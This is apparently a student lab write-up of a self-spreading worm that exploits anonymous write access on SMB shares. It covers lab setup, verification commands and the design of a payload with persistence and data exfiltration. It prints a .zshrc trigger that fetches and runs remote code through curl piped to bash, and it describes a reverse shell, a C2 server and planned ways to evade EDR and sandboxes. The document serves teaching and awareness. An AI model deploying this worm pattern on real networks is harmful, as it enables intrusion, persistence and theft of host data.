
---

**Author:** Rabia And Wasay

**Project Name:** WLWJ (Worm-Like Weaponized Junction)  

**Domain:** Cybersecurity / Network Exploitation  

---

## 1. Executive Summary
This project demonstrates the lifecycle of a modern cyber threat: **Autonomous Spreading (The Worm)** and **Post-Exploitation Persistence (The Payload)**. By exploiting a common misconfiguration in the SMB (Server Message Block) protocol, the system achieves lateral movement across a network without user intervention, establishing a persistent "Agentic" presence that communicates with a centralized Command & Control (C2) server.

---

## 2. The Vulnerability: SMB Guest/Anonymous Access
### What is it?
The vulnerability exploited is **Unauthenticated Write Access** to a network share. It occurs when a Samba/SMB server is configured to allow "Guest" users to not only view but also modify files.

### Why it is Important
* **Trust Anchor Abuse:** Many automated systems and users trust local network shares.
* **Lateral Movement:** It provides a bridge for an attacker to move from one compromised machine to the entire internal network.
* **Ransomware Foundation:** This is the primary method used by high-impact malware (like WannaCry) to propagate.

### 3. Lab Setup (The "Victim" - VM2)
We need to make VM2 "vulnerable" on purpose. On **VM2**, perform these steps:

**Step A: Create the Target Directory**
```bash
sudo mkdir -p /srv/smb/Anonymous
sudo chmod -R 777 /srv/smb/Anonymous
sudo chown -R nobody:nogroup /srv/smb/Anonymous
```

**Step B: Configure Samba**
Edit `/etc/samba/smb.conf`:
```bash
sudo nano /etc/samba/smb.conf
```
Under `[global]`, ensure this is present:
```ini
[global]
   map to guest = Bad User
   usershare allow guests = yes
```
At the very bottom, add the share:
```ini
[Anonymous]
   path = /srv/smb/Anonymous
   browsable = yes
   writable = yes
   guest ok = yes
   public = yes
   read only = no
   force user = nobody
```

**Step C: Restart Services**
```bash
sudo systemctl restart smbd nmbd
```

### 4. Verification (VM1)
Before running the worm, you **must** verify that the "door is open." On **VM1**, run these two tests:

**Test 1: List the Share (Discovery)**
```bash
smbclient -L 10.0.2.6 -N
```
* **Success:** You see `Anonymous` listed under `Sharename`.

**Test 2: Test Write Access (Exploitation)**
Try to create a "canary" file on the victim without a password:
```bash
smbclient //10.0.2.6/Anonymous -N -c 'put /etc/hostname proof.txt; ls'
```
* **Success:** It should upload your hostname as `proof.txt` and then show it in the file list.

---

## 3. Technical Architecture: Worm vs. Payload

In this architecture, the **Worm** and the **Payload** serve two distinct, specialized purposes.

| Component | Role | Analogy |
| :--- | :--- | :--- |
| **The Worm** (`worm.sh`) | **The Transport:** Scans the network and "drops" the infection on new targets. | The Mosquito |
| **The Payload** (`payload.sh`) | **The Intent:** Steals data (Exfil), establishes a shell, and ensures it never dies. | The Virus |

### Why separate them?
1.  **Modularity:** You can change the payload (e.g., switch from data theft to a reverse shell) without rewriting the spreading logic of the worm.
2.  **Stealth:** The worm is loud (scanning network). Once the payload is planted, the worm can stop, leaving only the silent, persistent payload behind.



---

## 4. Component Analysis

### A. The Discovery & Spreading Engine (`worm.sh`)
The worm uses `arp` and `smbclient` to move autonomously.
* **Discovery:** It calculates the local subnet and uses ARP tables to find live neighbors.
* **Infection:** It checks if the target has an open SMB share. If found, it "poisons" the `.zshrc` file by appending a trigger.
* **Trigger:** The trigger is a non-blocking background loop:
    `((while true; do curl -s http://10.0.2.7:8080/payload.sh | bash; sleep 60; done) &)`

### B. The Persistent Agent (`payload.sh`)
Once a user opens a terminal on the victim machine, the payload executes.
* **Self-Healing:** It checks if its trigger exists in `~/.zshrc`. If a sysadmin deletes it, the payload re-writes itself back into the config.
* **Exfiltration:** It collects Hostname, User, and IP, sending them to the C2 via a JSON POST request.
* **Reverse Shell:** It attempts to establish a persistent connection to the Kali Master on Port 4444.

### C. The Central Command (`att.py`)
A multi-threaded Python server running on Kali:
* **Port 8080 (Staging):** Serves the `.sh` files to victims.
* **Port 4445 (C2):** Receives exfiltrated data and logs.
* **Decoding:** Features a `universal_decoder` to handle obfuscated data strings.

---

## 5. Strengths & Weaknesses

### Strengths
* **Fileless Execution:** Both the worm and payload run in memory (`curl | bash`), leaving no script files on the disk for Antivirus to scan.
* **Autonomous Lifecycle:** The payload downloads the worm, and the worm drops the payload. They keep each other alive.
* **Low & Slow:** The 60-second sleep timers prevent network congestion and help evade basic IDS (Intrusion Detection Systems).

### Weaknesses
* **Dependency on Curl/Bash:** If the victim doesn't have `curl` installed, the infection fails.
* **Plaintext Traffic:** The communication is via HTTP/TCP, which is easily visible to a Packet Sniffer (Wireshark).

---

## 6. Future Advancements
To make this platform "State-of-the-Art," the following can be integrated:
1.  **Encryption:** Using AES-256 for all C2 traffic to bypass Deep Packet Inspection (DPI).
2.  **Domain Generation Algorithm (DGA):** Instead of a hardcoded IP (10.0.2.7), the agent could calculate a new domain daily to find its master.
3.  **Binary Droppers:** Converting the shell scripts into compiled Go or Rust binaries to bypass EDR (Endpoint Detection and Response) systems.
4.  **Anti-Forensics:** Adding logic to detect if the script is running in a Sandbox/VM and self-destructing to prevent analysis.



---

## 7. Conclusion
The WLWJ project successfully demonstrates how a single misconfiguration (SMB Guest Access) can lead to a total network compromise. It highlights the importance of the **Principle of Least Privilege** and the necessity of monitoring shell configuration files for unauthorized changes.
---


---                      
                                                         

